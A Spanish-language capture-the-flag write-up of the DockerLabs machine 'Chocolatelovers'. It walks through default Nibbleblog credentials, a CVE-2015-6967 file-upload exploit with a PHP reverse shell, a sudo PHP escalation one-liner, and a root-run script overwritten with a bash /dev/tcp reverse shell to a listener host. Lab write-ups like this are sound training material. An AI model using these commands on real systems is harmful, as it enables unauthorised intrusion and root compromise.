# Chocolatelovers (DockerLabs)

## Técnicas utilizadas

- **Escaneo con Nmap**: Identificación de puertos y servicios.
- **Reconocimiento manual del sitio web**: Descubrimiento del CMS Nibbleblog y su estructura interna.
- **Credenciales por defecto**: Acceso al panel de administración con `admin:admin`.
- **Vulnerabilidad de subida de archivos (RCE)**: Aprovechamiento del plugin vulnerable `my_image` para subir una reverse shell.
- **Reverse Shell**: Ejecución del payload remoto para obtener acceso como `www-data`.
- **Escalada de privilegios con sudo**: Uso de `sudo` para ejecutar PHP como el usuario `chocolate`.
- **Ejecución periódica como root**: Modificación de un script que es ejecutado por root cada 5 segundos, logrando una shell privilegiada.

## 1. Enumeración

### Nmap

Empezamos la máquina con un escaneo de puertos y servicios con nmap.

```text
# Nmap 7.95 scan initiated Tue May 20 04:18:49 2025 as: /usr/lib/nmap/nmap -p- --open -sVC -n -Pn --min-rate 5000 -oN escaneo.txt 172.17.0.2
Nmap scan report for 172.17.0.2
Host is up (0.0000030s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
MAC Address: 02:42:AC:11:00:02 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue May 20 04:18:56 2025 -- 1 IP address (1 host up) scanned in 7.01 seconds
```

Nmap nos muestra un solo puerto abierto el puerto HTTP 80, al parecer solo hay una página de apache por defecto, vamos a la web a ver que mas encontramos.

### 1. Enumeración web

![web1.png](images/web1.png)
En la web no hay nada después de hacer fuzzing sin obtener ningún resultado nos vamos a inspeccionar el código y encontramos un directorio de la aplicación nibbleblog.

![websourse.png](images/websourse.png)
Nos dirigimos allí y ya nos muestra donde se encuentra el panel de login.

![nibble1.png](images/nibble1.png)
![nibble2.png](images/nibble2.png)
## 2. Explotación

Probando algunas credenciales típicas conseguimos acceso con `admin:admin`

Investigando un poco en internet encontramos una página de incibe que nos expone una vulnerabilidad de file inclusion en un plugin de nibbleblog llamado my_image, con un CVE ; **CVE-2015-6967**

[https://www.incibe.es/index.php/incibe-cert/alerta-temprana/vulnerabilidades/cve-2015-6967](https://www.incibe.es/index.php/incibe-cert/alerta-temprana/vulnerabilidades/cve-2015-6967)

![cve-2015-6967.png](images/cve-2015-6967.png)
No se encuentra instalado, pero existe la posibilidad de hacerlo. Lo encontramos.

![plugin.png](images/plugin.png)
El plugin nos permite subir un archivo así que creamos  un reverse shell `PHP ,` concretamente, el de `PentestMonkey` (Se puede conseguir fácilmente en [https://www.revshells.com/](https://www.revshells.com/)) Lo subimos.

![subiendo.png](images/subiendo.png)
Vamos a buscarlo a la URL que ya nos había mencionado la página de incibe, `content/private/plugins/my_image/image.php.` 

![directorivuln.png](images/directorivuln.png)
La imagen está renombrada como `image.php`, ponemos `nc` en escucha y conseguimos acceso al servidor.

![dentrodata.png](images/dentrodata.png)
Una vez dentro y con el tratamiento de la tty hecho para estar más cómodos, toca escalar privilegios.

## 3. Escalada de privilegios

Somos usuario www-data probamos la escalada con `sudo -l` y nos permite usar `PHP` como usuario chocolate.

Usaremos este comando para abrir una bash como usuario chocolate (Puedes encontrarlo también en [https://gtfobins.github.io/](https://gtfobins.github.io/))

```bash
sudo -u chocolate /usr/bin/php -r 'system(”bash”);'
```

![sudoldata.png](images/sudoldata.png)
Para la siguiente escalada como root, parece que no nos sirve ni `sudo` ni ningún binario `SUID`, así que empezamos a investigar los procesos de la máquina y encontramos uno muy interesante

![tareas.png](images/tareas.png)
Parece que `root` está ejecutando un comando cada 5 segundos llamado `[script.sh](http://script.sh)`  almacenado en `/opt`.

![script.png](images/script.png)
El script en sí no tiene demasiado misterio pero tenemos permiso para modificarlo.

![script_propietario.png](images/script_propietario.png)
Probamos de modificarlo con nano pero la máquina se nos cuelga así que lo hacemos con echo, nos mandaremos una `shell` al puerto 4444 como `root`.

```bash
echo "<?php system('/bin/bash -c \"bash -i >& /dev/tcp/172.17.0.1/4444 0>&1\"'); ?>" > /opt/script.php
```

El comando funciona cuando `root` ejecuta el proceso y ya tenemos una `shell` como `root.` 

## 4. Máquina comprometida

¡Máquina powneada!

![shellroot.png](images/shellroot.png)